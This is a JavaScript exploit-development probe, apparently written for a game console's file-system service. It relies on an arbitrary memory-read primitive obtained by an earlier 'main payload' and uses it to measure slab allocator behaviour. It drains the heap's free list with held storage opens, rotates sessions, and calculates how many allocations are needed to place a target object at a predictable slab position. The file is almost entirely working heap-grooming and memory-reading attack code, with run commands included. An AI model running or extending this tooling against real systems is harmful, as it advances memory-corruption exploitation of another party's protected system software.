/*
 * Manipulate the FS heap, then read what the manipulation did to it.
 *
 * This payload runs after the main one and uses the retained FS-memory endpoint as an
 * oracle, not as a snapshot: it reads the class-51 slab that carries the retained array,
 * performs one storage open at a time on a fresh session, and reads the same slab after
 * each step. The per-chunk delta is the measurement: which chunks the open popped, how
 * many, and in what order they left the free list.
 *
 * The main payload ends with `globalThis.fsMemory` published: a retained cache array, its
 * owner and a descriptor the payload can retarget, which turns one IStorage::Read into a
 * read of any mapped FS-server address. This probe uses it for one question the wave model
 * has never answered with a measurement:
 *
 *   how many class-51 chunks does one `cmd 200` consume, and at which chunk of its slab
 *   did the array that aliased sit?
 *
 * Both come out of the address the payload already has. A class-51 slab is three pages and
 * eight 0x600 chunks that fill them exactly, so the chunk index is the low twelve bits of
 * the array address (`chunkIndexFromAddress`), and the slab base follows. One read of the
 * slab then classifies each chunk by its first cache descriptor: a contiguous run of cache
 * arrays is how many arrays the last storage open carved.
 *
 * The experiment's reads stay inside the slab, a window the boot proves mapped because the
 * array lives in it. The allocator step then reads the module's 6 MiB class pool, and only
 * after a zero-read bracket check places the watched array inside that pool; it runs last,
 * so a refusal (or worse) cannot cut off the open measurement.
 *
 * Run the main payload first, then:
 *   npm run example:heap-oracle -- <console-ip>
 *   npm run example:heap-oracle:logs -- <console-ip>    (writes logs/<timestamp>.log)
 *
 * `--save-logs` forces verbose logging, sends the run to a timestamped file under logs/
 * instead of stdout, and prints its path: that file is what the plan's traceability step
 * archives next to the bench log it belongs to. Without it the probe's lines scroll by in
 * the terminal and are gone.
 *
 * The array must come from a fresh boot to be readable as an open's geometry: after a
 * failed attempt the slab can hold chunks from an earlier candidate.
 */

import coreRuntime from "../src/core/runtime.mjs";
import {openFsMemory, readFsMemory, releaseFsMemory} from "../src/core/helpers/fs-memory.mjs";
import {chunkIndexFromAddress, describeSlab, diffSlabs, formatSlabChunk,
    formatSlabDelta, formatSlabSummary, harvestSlabNodes, walkFreeChain} from "../src/core/helpers/fs-heap.mjs";
import {describeAnchor, probeStateHead} from "../src/core/helpers/fs-allocator.mjs";

const {allocPage, beginAllocationTracking, closeHandle, endAllocationTracking,
    freeTrackedAllocations, ipcStorageRead, log, openContentStorageDiagnostic,
    openFspSession, readAllocationCounters, waitMs} = coreRuntime;

/* Counters whose movement is read in the drain test; the rest are logged when they move. */
const CONTROL_WINDOW_MS = 40;

/*
 * Storages opened one at a time and held, each followed by a read of the same slab, until the
 * slab moves or the budget runs out. Holding matters: a closed storage returns its chunks to
 * the class free list, which refills the head and hides the drain. A session holds eight
 * content storages, so a second session continues the drain past the first eight.
 */
const DRAIN_OPENS = 16;

/*
 * Deliberately below the platform's eight, so the log has to rotate sessions to finish the
 * drain. A rotation that fails to happen would show up as a refused open before the slab is
 * full, which is the failure this constant is here to catch.
 */
const STORAGES_PER_SESSION = 4;

/*
 * Two measurements, two modes, because they interfere. A read writes the 0x4000 descriptor
 * into the chunk this very slab just handed out, and a descriptor at +0x00 reads like a link
 * in the free chain, so a drain measured with reads in the loop reports a chain that never
 * empties. "drain" measures the drain and stops short; "read" measures what a read costs.
 */
const PROBE_MODE = "drain";

/*
 * Reading the allocator state lives in the module's image, and the retained endpoint does not
 * reach it: three console runs died on that read, on two different module bases, including
 * the one corroborated by the array landing page-aligned inside the pool. Heap pages read
 * fine; the module's .bss aborts the server. The flag stays off until a mapping oracle exists
 * (svcQueryMemory through the native-launch stubs, a different project), because a probe is
 * not worth a server.
 */
const READ_ALLOCATOR_STATE = false;

/*
 * The node search reads pages this payload has not proven. A slab sits inside a contiguous
 * pool, so the pages just above and below it are almost certainly mapped, but "almost" is a
 * gamble on the server: one unmapped page and the FS process is gone. The radius below is
 * deliberately small, every page is logged before it is read so a crash names itself, and the
 * flag stays off until someone decides the gamble is worth it.
 */
const SCAN_FOR_NODE = false;
const NODE_SCAN_RADIUS = 0x20000;

/* Strides of the two classes whose slab geometry is measured on this build. */
const KNOWN_STRIDES = {42: 0x330, 51: 0x600};

export async function run() {
    const snapshot = globalThis.fsMemory;

    if (!snapshot) {
        await log("Run the main payload successfully before this probe.");
        return;
    }

    const allocations = beginAllocationTracking();

    if (!allocations) {
        await log("Another payload is using allocation tracking.");
        return;
    }

    let opened = false;

    try {
        const fsMemory = await openFsMemory();
        opened = true;

        /*
         * The chunk index is the measurement that costs nothing: it comes from the address
         * alone, so it is logged before the read that could fail.
         */
        const position = chunkIndexFromAddress(fsMemory.array);

        if (!position.ok) {
            await log("ORACLE refused: " + position.reason + " for array " + hex(fsMemory.array));
            return;
        }

        await log("ORACLE array=" + hex(fsMemory.array) + " · k=" + position.index + " · slab=" + hex(position.slabBase) + " · reading that slab only");

        const slab = await describeSlab({read: readFsMemory, chunkAddress: fsMemory.array});

        if (!slab.ok) {
            await log("ORACLE slab decode refused: " + slab.reason);
            return;
        }

        await log(formatSlabSummary(slab, "class-51"));

        for (const chunk of slab.chunks) {
            await log(formatSlabChunk(chunk, chunk.index === slab.index));
        }

        await log(verdictLine(slab));

        /* `slab.chain` holds chunk indices; the walker needs the chunk's address. */
        const chainHead = slab.chain.length > 0 ?
            slab.slabBase + slab.chain[0] * slab.stride : 0;
        const chain = await walkFreeChain({read: readFsMemory, head: chainHead,
            start: slab.slabBase, end: slab.slabBase + slab.slabBytes});

        await log(chainLine(chain, slab));

        if (SCAN_FOR_NODE) {
            const harvest = await scanForNodes(slab);

            for (const line of harvest.lines) {
                await log(line);
            }
        }

        /* The experiment goes first: every read it makes is inside the slab this probe just
         * proved mapped, so the measurement survives anything the allocator step can do. */
        /*
         * 1 is the expHeap byte counter the pipeline uses for its open footprints; the drain
         * may also charge it, and 9 auxiliaries charged to the path class would shift `c` and
         * ruin the aim. A quiet window first, because the counters move on their own.
         */
        const pktBuf = allocPage(0x2000);
        const counterSession = openFspSession();
        const controlBefore = counterSession ?
            readAllocationCounters(counterSession, pktBuf) : null;

        await waitMs(CONTROL_WINDOW_MS);

        const controlAfter = counterSession ?
            readAllocationCounters(counterSession, pktBuf) : null;

        await log("ORACLE counters control (" + CONTROL_WINDOW_MS + " ms, no operation): " +
            counterDeltas(controlBefore, controlAfter) + " · raw " + counterRaw(controlBefore));

        const experiment = await runOpenSteps(fsMemory);
        await log(experiment.summary);

        /*
         * The close path is what makes a second attempt in the same boot possible: if closing
         * the held storages puts the free list back the way it was, the next attempt starts
         * from the same layout and a measured `a` stays valid. Read once after the handles are
         * closed and compare against the layout this run started from.
         */
        const drainAfter = counterSession ?
            readAllocationCounters(counterSession, pktBuf) : null;

        await log("ORACLE counters drain (9 held opens): " + counterDeltas(controlAfter, drainAfter));

        if (counterSession) {
            closeHandle(counterSession);
        }

        const restored = await describeSlab({read: readFsMemory, chunkAddress: fsMemory.array});

        await log(formatSlabDelta(diffSlabs(slab, restored), "post-close restore"));
        await log(restoreLine(slab, restored));

        await log(mapLine(fsMemory));

        if (READ_ALLOCATOR_STATE) {
            const head = await probeStateHead({read: readFsMemory, layout: fsMemory.domainLayout});

            if (!head.ok) {
                await log("ORACLE state head refused: " + head.reason + ".");
            } else {
                await log("ORACLE state head=" + hex(head.head) + " at " + hex(head.address) +
                    " (module=" + hex(head.moduleBase) + " delta=" + hex(head.vtableDelta) +
                    " pool=[" + hex(head.poolStart) + ", " + hex(head.poolEnd) + "))" +
                    " · inPool=" + head.headInPool + " aligned=" + head.headAligned + " · not followed");
            }
        }
    } catch (error) {
        await log("ORACLE read failed: " + String(error?.message || error));
    } finally {
        if (opened) {
            try {
                const pointer = await releaseFsMemory();
                await log("ORACLE descriptor parked at " + hex(pointer) + ".");
            } catch (error) {
                await log("ORACLE could not park the descriptor: " +
                    String(error?.message || error));
            }
        }

        if (endAllocationTracking(allocations)) {
            freeTrackedAllocations(allocations);
        }
    }
}

/*
 * Open one storage at a time and read the same slab after each step, then close them all
 * and read once more. Every step is one `cmd 200` on a fresh session, the same request the
 * pipeline sends to open its candidate, so the chunk churn it measures is the churn a
 * candidate's open produces.
 *
 * Nothing here touches the retained endpoint: the session and the storages are this
 * payload's own, and they are closed before the probe parks its descriptor.
 */
async function runOpenSteps(fsMemory) {
    const handles = [];
    const sessions = [];
    let session = 0;
    let sessionOpens = 0;
    let previous = await describeSlab({read: readFsMemory, chunkAddress: fsMemory.array});
    const trace = {firstPop: 0, poppedHere: 0, upstream: 0, full: false,
        headFirst: 0, headNotFirst: 0, beyond: null, rotations: 0};

    try {
        for (let step = 1; step <= DRAIN_OPENS; step++) {
            if (!session || sessionOpens === STORAGES_PER_SESSION) {
                session = openFspSession();

                if (!session) {
                    await log("ORACLE drain stopped at step " + step + ": no fsp-srv session could be opened.");
                    break;
                }

                sessions.push(session);
                sessionOpens = 0;
                trace.rotations++;
                await log("ORACLE session #" + trace.rotations + " opened at step " + step +
                    " (" + handles.length + " storage(s) still held).");
            }

            const open = openContentStorageDiagnostic(session);

            if (!open.handle) {
                await log("ORACLE step open " + step + ": refused (transport=" + open.transport +
                    " result=" + open.result + ") after " + handles.length + " held opens.");
                break;
            }

            handles.push(open.handle);
            sessionOpens++;

            const after = await describeSlab({read: readFsMemory, chunkAddress: fsMemory.array});
            const diff = diffSlabs(previous, after);

            /*
             * The slab is full, so this open had nowhere to go inside it. If the slab still
             * does not move, the allocator served the request from another slab: that is the
             * measurement behind M1, because it means the next candidate starts elsewhere.
             */
            if (trace.full) {
                trace.beyond = {changed: (diff?.changes.length ?? 0) > 0, chain: after.chain.length};
                await log("ORACLE beyond-full open " + step + ": " +
                    (trace.beyond.changed ? "the slab still moved" : "the slab did not move") +
                    " · free list " + after.chain.length + " chunks");
                break;
            }

            if (diff?.changes.length) {
                const popped = countPopped(diff);
                const head = diff.chain.before[0];
                const poppedIndex = diff.changes[0].index;

                if (!trace.firstPop) {
                    trace.firstPop = step;
                    trace.upstream = step - 1;
                }

                trace.poppedHere += popped;

                if (head === poppedIndex) {
                    trace.headFirst++;
                } else {
                    trace.headNotFirst++;
                }

                await log(formatSlabDelta(diff, "step open " + step) + " · popped " + popped +
                    " · head-first=" + (head === poppedIndex ? "yes" : "no"));

                /*
                 * The candidate does open *and* read. If the read path takes a second
                 * class-51 chunk, every auxiliary count derived from opens alone is short.
                 * Only measured in "read" mode: the descriptor it writes would otherwise
                 * pose as a chain link in the drain this same run is counting.
                 */
                if (PROBE_MODE === "read") {
                    const readDiff = await readAndDiff(open.handle, after);

                    await log(readDiff);
                }
            }

            previous = after;

            if (after.chain.length === 0) {
                trace.full = true;
                await log("ORACLE slab is full after " + step + " held opens: every chunk is out of the free list.");
                previous = await undoOne({handles, session, previous, trace});
            }
        }
    } finally {
        while (handles.length > 0) {
            closeHandle(handles.pop());
        }

        while (sessions.length > 0) {
            closeHandle(sessions.pop());
        }
    }

    return {summary: drainVerdict(trace, previous)};
}

/*
 * The counters that moved, as `index:delta`. Summing them is meaningless (they are
 * heterogeneous and some are peaks that reset when read), so the line names the index and
 * lets the log carry the raw movement.
 */
/* The first counters verbatim, so "no delta" can be told from "all zeroes". */
function counterRaw(values) {
    if (!values) {
        return "unavailable";
    }

    return values.slice(0, 6).map(value => value.toString(16)).join(" ");
}

function counterDeltas(before, after) {
    if (!before || !after) {
        return "unavailable";
    }

    const moved = [];

    for (let index = 0; index < Math.min(before.length, after.length); index++) {
        const delta = after[index] - before[index];

        if (delta !== 0) {
            moved.push(index + ":" + (delta > 0 ? "+" : "") + delta.toString(16));
        }
    }

    if (moved.length === 0) {
        return "no counter moved";
    }

    return moved.join(" ");
}

/*
 * Does reading the storage that just opened take another chunk? One 16-byte read, then the
 * same slab again. A silent read keeps the open count sufficient for M1; a read that costs a
 * chunk would have to be counted too.
 */
async function readAndDiff(handle, before) {
    const buffer = allocPage(0x1000);
    const read = ipcStorageRead(handle, 0, 16, buffer);

    if (!read || read.error !== 0) {
        return "ORACLE read: unavailable (transport=" + (read?.transport ?? "?") + " result=" +
            (read?.error ?? "?") + ").";
    }

    const after = await describeSlab({read: readFsMemory, chunkAddress: before.slabBase});

    return formatSlabDelta(diffSlabs(before, after), "read after open");
}

/*
 * Close exactly one storage and open one again. The close should put its chunk back at the
 * head of the chain and the open should take it straight back: that is what lets an attempt
 * undo its own last auxiliary instead of leaving the list shifted for the next one.
 */
async function undoOne({handles, session, previous, trace}) {
    if (handles.length === 0) {
        return previous;
    }

    closeHandle(handles.pop());

    const afterClose = await describeSlab({read: readFsMemory, chunkAddress: previous.slabBase});

    await log(formatSlabDelta(diffSlabs(previous, afterClose), "close one"));

    const reopen = openContentStorageDiagnostic(session);

    if (!reopen.handle) {
        await log("ORACLE reopen after close-one: refused.");
        return afterClose;
    }

    handles.push(reopen.handle);

    const afterReopen = await describeSlab({read: readFsMemory, chunkAddress: previous.slabBase});

    await log(formatSlabDelta(diffSlabs(afterClose, afterReopen), "reopen one"));
    trace.undoTested = true;

    return afterReopen;
}

/*
 * How many chunks left the free list in one open. The chain length is the count that matters:
 * a chunk can leave without its kind changing for the better, which is what the two filler
 * chunks did (`other -> free`). Counting kind transitions misses them; counting the chain
 * shrinking does not.
 */
function countPopped(diff) {
    if (!diff) {
        return 0;
    }

    return Math.max(0, diff.chain.before.length - diff.chain.after.length);
}

/*
 * The number M1 needs. With one chunk per open, the opens that drain every free class-51
 * chunk ahead of the candidate are the same number as that chunk count: `upstream` for the
 * slabs served before ours, `poppedHere` for the chunks ours gave. One more open then starts
 * a board that is empty, so the candidate's array lands on its first chunk, `k = 0`.
 */
function drainVerdict(trace, last) {
    const f = trace.upstream + trace.poppedHere;

    if (!trace.firstPop) {
        return "ORACLE drain: no change in " + DRAIN_OPENS + " held opens; the class-51 head is further upstream than this slab.";
    }

    const beyond = trace.beyond === null ? "not tested"
        : (trace.beyond.changed ? "moved" : "held");
    const parts = ["first pop at open " + trace.firstPop, "upstream=" + trace.upstream,
        "poppedHere=" + trace.poppedHere, "f_51=" + f + " chunks", "slabFull=" + trace.full,
        "sessions=" + trace.rotations,
        "head-first=" + trace.headFirst + "/" + (trace.headFirst + trace.headNotFirst),
        "beyond-full=" + beyond, "free list left " + last.chain.length];

    return "ORACLE drain: " + parts.join(" · ") + " · M1 needs " + f +
        " auxiliaries, then the candidate carves a fresh slab at k=0.";
}

/*
 * Whether closing the storages gave the chunks back. A restored layout means a second attempt
 * in the same boot sees what the first one saw, which is the condition for reusing a measured
 * auxiliary count instead of re-deriving it after every attempt.
 */
function restoreLine(before, after) {
    if (!after?.ok || !before?.ok) {
        return "ORACLE restore: the slab could not be read again.";
    }

    const sameChain = before.chain.join(">") === after.chain.join(">");
    const sameLive = before.live.length === after.live.length &&
        before.live.start === after.live.start;
    const sameFingerprints = before.fingerprints === after.fingerprints;

    const chain = before.chain.join(">") + " -> " + after.chain.join(">");
    const fingerprints = before.fingerprints + "->" + after.fingerprints +
        (sameFingerprints ? " (same)" : " (changed)");
    const parts = ["chain " + (sameChain ? "identical" : "different") + " (" + chain + ")",
        "live " + (sameLive ? "identical" : "different"), "fingerprints " + fingerprints];

    return "ORACLE restore: " + parts.join(" · ");
}

/*
 * The per-slab chain, followed inside the slab only. The line answers a question the chunk
 * map cannot: whether the free list is slab-local or threads the whole class. A link that
 * leaves the slab comes back as a refusal with its address, never as a read.
 */
function chainLine(chain, slab) {
    if (!chain.ok) {
        return "ORACLE chain refused: " + chain.reason + ".";
    }

    const hops = chain.hops.map(hop => hop.index + ">" + (hop.next === 0 ? "null" : "?"));

    if (chain.leftInterval) {
        return "ORACLE chain is not slab-local: " + hops.join(" ") + " -> leaves the slab at " +
            hex(chain.refused) + " (not followed)";
    }

    return "ORACLE chain " + hops.join(" ") + " · ended=" + chain.ended +
        " · slab-local=true · window=[" + hex(slab.slabBase) + ", " +
        hex(slab.slabBase + slab.slabBytes - 1) + "]";
}

/*
 * Harvest every slab node in the pages around the watched slab, logging each page before it
 * is read. One node of a class is enough to walk that class's list, so a window that contains
 * a class-42 node hands over the path buffers, which is what the wave dose actually fills.
 */
async function scanForNodes(slab) {
    const windowStart = slab.slabBase - NODE_SCAN_RADIUS;
    const windowEnd = slab.slabBase + slab.slabBytes + NODE_SCAN_RADIUS;
    const lines = [];

    lines.push("ORACLE node scan window=[" + hex(windowStart) + ", " + hex(windowEnd) + ") · " +
        "pages " + ((windowEnd - windowStart) / 0x1000) + " · first " + hex(windowStart));

    const harvest = await harvestSlabNodes({read: readFsMemory, windowStart, windowEnd,
        strideByClass: KNOWN_STRIDES});

    for (const node of harvest.nodes) {
        lines.push("ORACLE node class=" + node.class + " at " + hex(node.address) +
            " · slab=" + hex(node.base) + " (" + (node.slabBytes / 0x1000) + " pages)" +
            " · used=" + node.used + "/" + (node.chunks || "?") +
            " cursor=" + hex(node.cursor) + " free=[" + node.free.join(",") + "]" +
            " · next=" + hex(node.next) + " prev=" + hex(node.previous));
    }

    if (harvest.nodes.length === 0) {
        lines.push("ORACLE node scan: no well-formed node in " + harvest.pages + " pages.");
    }

    return {lines};
}

/*
 * The anchor line, built from the published snapshot alone: no read, nothing to crash.
 *
 * The vtable's low twelve bits are the whole question. They answered 0x420 on one boot, and
 * the flat image puts that vtable at 0x2b5400 with 0x400 low bits, so the flat layout and the
 * runtime module differ by 0x20 somewhere. If the value moves between boots, no absolute image
 * offset is reachable from here at all, and the allocator read stays off for good.
 */
function mapLine(fsMemory) {
    const anchor = describeAnchor(fsMemory.domainLayout);

    if (!anchor.ok) {
        return "ORACLE map skipped: " + anchor.reason + ".";
    }

    const fields = anchor.fields;
    const parts = ["ORACLE map rootVptr=" + hex(anchor.rootVptr) +
        " low=" + hex(anchor.lowBits) +
        " aligned=" + hex(anchor.alignedBase)];

    for (const name of ["manager", "object", "domain", "table"]) {
        if (fields[name] !== null) {
            parts.push(name + "=" + hex(fields[name]));
        }
    }

    parts.push("array-manager=" + (fields.manager === null ? "?" :
        hex(fsMemory.array - fields.manager)));

    return parts.join(" · ");
}

/*
 * The slab is a history, not a count. A live run is how many arrays are still open side by
 * side; the fingerprint count adds the chunks that held an array and were released since.
 * Neither is `s` on its own: `s` needs a before/after pair around one open. The line states
 * the three observables and leaves the reading to the log that carries them.
 */
function verdictLine(slab) {
    const live = slab.live.length;
    const freed = slab.fingerprints - live;
    const nodes = slab.chain.length;

    if (!live) {
        return "ORACLE verdict: no live array in this slab. The endpoint chunk is the probe's own rewrite; re-run the main payload before reading it again.";
    }

    return "ORACLE verdict: " + live + " live array" + (live === 1 ? "" : "s") + " from chunk " +
        slab.live.start + " · " + freed + " other chunk" + (freed === 1 ? "" : "s") +
        " carry a 0x4000 cache descriptor (read then released) · free list of " +
        nodes + " chunk" + (nodes === 1 ? "" : "s") + " · s needs a before/after pair around one open.";
}

function hex(value) {
    const numeric = Number(value);

    if (!Number.isSafeInteger(numeric) || numeric < 0) {
        return "0x?";
    }

    return "0x" + numeric.toString(16);
}
